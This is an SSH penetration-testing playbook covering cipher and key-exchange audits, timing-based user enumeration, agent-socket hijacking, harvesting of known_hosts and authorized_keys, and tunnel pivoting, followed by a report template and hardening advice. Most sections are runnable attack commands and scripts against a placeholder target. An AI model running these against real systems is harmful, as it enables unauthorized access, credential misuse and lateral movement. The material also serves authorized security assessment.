# Advanced SSH Security Testing — Algorithm Audit, Timing Attacks & Tunnel Abuse

## Overview
Advanced SSH penetration testing playbook beyond basic credential attacks. Covers algorithm
enumeration and weak cryptographic configuration detection, key exchange vulnerability assessment,
user enumeration via timing side-channels, SSH agent forwarding exploitation, known_hosts
file reconnaissance for lateral movement, and SSH tunnel hijacking techniques. These methods
target SSH infrastructure weaknesses that survive even with key-based authentication.

## Prerequisites
```bash
apt-get update && apt-get install -y nmap openssh-client ssh-audit python3-paramiko hydra
pip install paramiko
mkdir -p /workspace/output
export TARGET="10.10.10.80"
export TARGET_USER="admin"
```

---

## Phase 1: Algorithm Enumeration & Weak Cipher Detection

```bash
# Full SSH audit with ssh-audit
ssh-audit $TARGET | tee /workspace/output/${TARGET}_ssh_audit.txt

# Nmap SSH algorithm enumeration
nmap -p 22 --script ssh2-enum-algos $TARGET \
  -oN /workspace/output/${TARGET}_ssh_algos.txt

# Check for specific weak algorithms
nmap -p 22 --script ssh2-enum-algos $TARGET 2>/dev/null \
  | grep -iE "arcfour|blowfish|3des|cbc|sha1|diffie-hellman-group1\|diffie-hellman-group14-sha1"

# Manual cipher negotiation test (force weak cipher)
ssh -vvv -o KexAlgorithms=diffie-hellman-group1-sha1 \
  -o Ciphers=aes128-cbc -o MACs=hmac-sha1 \
  $TARGET_USER@$TARGET 2>&1 | grep -i "kex\|cipher\|mac" \
  | tee /workspace/output/${TARGET}_ssh_weak_cipher.txt

# Test for CBC mode ciphers (CVE-2008-5161)
ssh -vvv -o Ciphers=aes128-cbc,aes256-cbc,3des-cbc \
  $TARGET_USER@$TARGET 2>&1 | grep "cipher"

# Check SSH version
ssh -vvv $TARGET_USER@$TARGET 2>&1 | grep "remote software version" \
  | tee /workspace/output/${TARGET}_ssh_version.txt

# Nmap hostkey check
nmap -p 22 --script ssh-hostkey --script-args ssh_hostkey=full $TARGET \
  -oN /workspace/output/${TARGET}_ssh_hostkeys.txt

# Check for short RSA key lengths
nmap -p 22 --script ssh-hostkey $TARGET 2>/dev/null \
  | grep -E "([0-9]+) bit" | while read line; do
    bits=$(echo "$line" | grep -oE '[0-9]+' | head -1)
    [ "$bits" -lt 2048 ] 2>/dev/null && echo "WEAK KEY: $line"
  done
```

---

## Phase 2: Key Exchange Vulnerability Testing

```bash
# Test for Terrapin attack (CVE-2023-48795)
ssh-audit $TARGET 2>/dev/null | grep -i "terrapin\|CVE-2023-48795" \
  | tee /workspace/output/${TARGET}_ssh_terrapin.txt

# Check if strict key exchange is supported (Terrapin mitigation)
ssh -vvv $TARGET_USER@$TARGET 2>&1 \
  | grep -i "strict\|kex_strict"

# Test Diffie-Hellman group1 (1024-bit, breakable by nation-state)
ssh -vvv -o KexAlgorithms=diffie-hellman-group1-sha1 \
  $TARGET_USER@$TARGET 2>&1 | grep "kex:"

# Test Diffie-Hellman group14 with SHA1 (acceptable but not ideal)
ssh -vvv -o KexAlgorithms=diffie-hellman-group14-sha1 \
  $TARGET_USER@$TARGET 2>&1 | grep "kex:"

# Test for custom DH group parameters
ssh -vvv -o KexAlgorithms=diffie-hellman-group-exchange-sha256 \
  $TARGET_USER@$TARGET 2>&1 | grep -i "bits\|group"

# Test rsa-sha2 support (SHA1 signatures deprecated)
ssh -vvv -o HostKeyAlgorithms=ssh-rsa \
  $TARGET_USER@$TARGET 2>&1 | grep "host key algorithm"

# Check for ed25519 support (modern, preferred)
ssh -vvv -o HostKeyAlgorithms=ssh-ed25519 \
  $TARGET_USER@$TARGET 2>&1 | grep "host key algorithm"

# Test for ECDSA NIST curve support (potential backdoor concerns)
ssh -vvv -o HostKeyAlgorithms=ecdsa-sha2-nistp256 \
  $TARGET_USER@$TARGET 2>&1 | grep "host key algorithm"
```

---

## Phase 3: User Enumeration via Timing Attack

```bash
# CVE-2018-15473 — OpenSSH user enumeration via timing
# Valid users produce different response timing than invalid ones

# Python-based timing enumeration
python3 -c "
import paramiko
import time
import sys

target = '$TARGET'
usernames = ['root','admin','user','test','www-data','nobody','postgres',
             'mysql','oracle','git','jenkins','deploy','ansible','vagrant',
             'ubuntu','ec2-user','centos','nonexistent_user_xyz123']

for user in usernames:
    times = []
    for _ in range(3):
        start = time.time()
        try:
            t = paramiko.Transport(target)
            t.start_client()
            t.auth_password(user, 'invalidpassword12345')
        except paramiko.AuthenticationException:
            pass
        except Exception:
            pass
        finally:
            try: t.close()
            except: pass
        times.append(time.time() - start)
    avg = sum(times) / len(times)
    print(f'{user}: {avg:.4f}s avg')
" 2>/dev/null | tee /workspace/output/${TARGET}_ssh_user_enum.txt

# Nmap-based user enumeration (if patched may not work)
nmap -p 22 --script ssh-auth-methods $TARGET \
  -oN /workspace/output/${TARGET}_ssh_auth_methods.txt

# Check if password authentication is enabled
ssh -vvv -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no \
  test@$TARGET 2>&1 | grep -i "authentications that can continue\|password"

# Check for keyboard-interactive
ssh -vvv -o PreferredAuthentications=keyboard-interactive \
  test@$TARGET 2>&1 | grep -i "auth method\|keyboard"

# Hydra SSH user enumeration (slow but effective)
hydra -L /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt \
  -p invalid_password_xyz $TARGET ssh -t 4 -e n \
  -o /workspace/output/${TARGET}_ssh_hydra_enum.txt 2>&1 \
  | grep -v "invalid password"
```

---

## Phase 4: SSH Agent Forwarding Abuse

```bash
# Detect if agent forwarding is enabled on server
ssh -vvv $TARGET_USER@$TARGET 2>&1 | grep -i "agent"

# Check sshd_config for agent forwarding (requires access)
ssh $TARGET_USER@$TARGET "grep -i 'AllowAgentForwarding\|ForwardAgent' /etc/ssh/sshd_config" \
  2>/dev/null

# If agent forwarding is enabled, check for active agent sockets
ssh $TARGET_USER@$TARGET 'find /tmp -name "agent.*" -type s 2>/dev/null' \
  | tee /workspace/output/${TARGET}_ssh_agent_sockets.txt

# Hijack another user's agent socket (requires access to their socket)
ssh $TARGET_USER@$TARGET '
  for sock in /tmp/ssh-*/agent.*; do
    if [ -S "$sock" ]; then
      echo "Found socket: $sock"
      SSH_AUTH_SOCK=$sock ssh-add -l 2>/dev/null && echo "KEYS AVAILABLE in $sock"
    fi
  done
' | tee /workspace/output/${TARGET}_ssh_agent_hijack.txt

# Enumerate keys available through forwarded agent
ssh $TARGET_USER@$TARGET "SSH_AUTH_SOCK=\$SSH_AUTH_SOCK ssh-add -l" 2>/dev/null

# Pivot through forwarded agent to another host
# (from compromised server, use victim's forwarded keys)
ssh $TARGET_USER@$TARGET "ssh -o StrictHostKeyChecking=no nexthost.internal" 2>&1

# Check for ProxyJump/ProxyCommand configs that expose agent
ssh $TARGET_USER@$TARGET "cat ~/.ssh/config 2>/dev/null" \
  | grep -i "forward\|proxy\|jump"
```

---

## Phase 5: known_hosts Reconnaissance

```bash
# Extract known_hosts for lateral movement targets
ssh $TARGET_USER@$TARGET "cat ~/.ssh/known_hosts 2>/dev/null" \
  | tee /workspace/output/${TARGET}_ssh_known_hosts.txt

# If known_hosts is hashed, try to crack common hostnames
ssh $TARGET_USER@$TARGET '
  for host in $(seq 1 254); do
    ssh-keygen -F "10.10.10.$host" 2>/dev/null && echo "MATCH: 10.10.10.$host"
  done
' | tee /workspace/output/${TARGET}_ssh_known_hosts_cracked.txt

# Check common internal hostnames against hashed known_hosts
ssh $TARGET_USER@$TARGET '
  for name in web db app mail git jenkins ci cd prod staging dev; do
    for suffix in "" ".internal" ".local" ".corp.local"; do
      ssh-keygen -F "${name}${suffix}" 2>/dev/null && echo "MATCH: ${name}${suffix}"
    done
  done
'

# Extract authorized_keys for other trust relationships
ssh $TARGET_USER@$TARGET "cat ~/.ssh/authorized_keys 2>/dev/null" \
  | tee /workspace/output/${TARGET}_ssh_authorized_keys.txt

# Check for other users' SSH directories
ssh $TARGET_USER@$TARGET '
  for dir in /home/*/.ssh /root/.ssh; do
    [ -d "$dir" ] && echo "Found: $dir" && ls -la "$dir" 2>/dev/null
  done
' | tee /workspace/output/${TARGET}_ssh_dirs.txt

# Extract SSH config for proxy chains and jump hosts
ssh $TARGET_USER@$TARGET "cat ~/.ssh/config 2>/dev/null" \
  | tee /workspace/output/${TARGET}_ssh_config.txt
```

---

## Phase 6: SSH Tunnel Hijacking & Abuse

```bash
# Detect active SSH tunnels on compromised host
ssh $TARGET_USER@$TARGET '
  ss -tlnp | grep ssh
  ps aux | grep "ssh.*-[LRD]"
' | tee /workspace/output/${TARGET}_ssh_tunnels.txt

# List all SSH connections with tunnel info
ssh $TARGET_USER@$TARGET "ss -tnp | grep ':22\|ssh'" \
  | tee /workspace/output/${TARGET}_ssh_connections.txt

# Check for existing SOCKS proxy tunnels
ssh $TARGET_USER@$TARGET "ps aux | grep 'ssh.*-D'" 2>/dev/null

# Create local port forward to access internal services
ssh -L 8080:internal-web.corp.local:80 $TARGET_USER@$TARGET -N -f
curl http://127.0.0.1:8080

# Create dynamic SOCKS proxy for network pivoting
ssh -D 9050 $TARGET_USER@$TARGET -N -f
proxychains nmap -sT -p 80,443,8080 internal-web.corp.local

# Remote port forward — expose internal service externally
ssh -R 4444:127.0.0.1:3306 $TARGET_USER@$TARGET -N -f

# Check for GatewayPorts configuration (allows binding to all interfaces)
ssh $TARGET_USER@$TARGET "grep -i 'GatewayPorts' /etc/ssh/sshd_config" 2>/dev/null

# Detect PermitTunnel for layer-2/3 VPN tunnels
ssh $TARGET_USER@$TARGET "grep -i 'PermitTunnel' /etc/ssh/sshd_config" 2>/dev/null

# Check for SSH escape sequences (active session hijacking)
# ~C opens SSH command line in existing session
# ~# lists forwarded connections
echo "In an active SSH session, press: ~C to open command line, ~# to list forwards"

# Monitor for new SSH connections (on compromised host)
ssh $TARGET_USER@$TARGET "watch -n 1 'ss -tnp | grep :22 | grep ESTABLISHED'" &
```

---

## Report Template

```
# Advanced SSH Security Assessment — [TARGET]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of SSH security configuration and exposure]

## Findings

### 1. Cryptographic Configuration
- Weak KEX algorithms: [list]
- Weak ciphers: [list]
- Weak MACs: [list]
- Host key types/sizes: [list]
- Terrapin (CVE-2023-48795): [VULNERABLE/PATCHED]

### 2. User Enumeration
- Timing attack feasible: [YES/NO]
- Valid users discovered: [list]
- Auth methods enabled: [password/publickey/keyboard-interactive]

### 3. Agent Forwarding
- Enabled: [YES/NO]
- Active agent sockets found: [count]
- Keys accessible via hijack: [count]

### 4. Lateral Movement via known_hosts
- Hosts discovered: [count]
- Internal hostnames: [list]
- Trust relationships: [authorized_keys analysis]

### 5. Tunnel Configuration
- Active tunnels: [list]
- GatewayPorts: [yes/no]
- PermitTunnel: [yes/no]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Disable weak algorithms (diffie-hellman-group1-sha1, arcfour, 3des-cbc)
2. Use Ed25519 host keys with minimum RSA 4096-bit
3. Disable SSH agent forwarding unless explicitly required
4. Hash known_hosts entries and rotate regularly
5. Implement SSH certificate-based authentication
6. Disable GatewayPorts and PermitTunnel unless needed
7. Enable strict key exchange countermeasures for Terrapin
8. Use AllowUsers/AllowGroups to restrict SSH access
```

---

## Pro Tips

1. **ssh-audit** is the single best tool for SSH configuration assessment — run it first, always
2. **Terrapin attack** affects virtually all SSH implementations — check for `kex-strict-*` extension support
3. **Agent forwarding hijack** is trivial if you have root on the intermediate host — always use `ProxyJump` instead
4. **Hashed known_hosts** can be cracked by testing candidate hostnames with `ssh-keygen -F`
5. **SSH escape `~C`** in an active session opens a command line for adding tunnels without reconnecting
6. **CBC ciphers** enable plaintext recovery attacks — they should never be enabled

## Summary

Advanced SSH testing flow: run ssh-audit for full algorithm analysis → test weak KEX/cipher negotiation → check Terrapin vulnerability → attempt timing-based user enumeration → check for agent forwarding and hijack sockets → extract known_hosts for lateral movement targets → enumerate authorized_keys trust relationships → map active tunnels → test tunnel creation for pivoting → review sshd_config for dangerous settings.
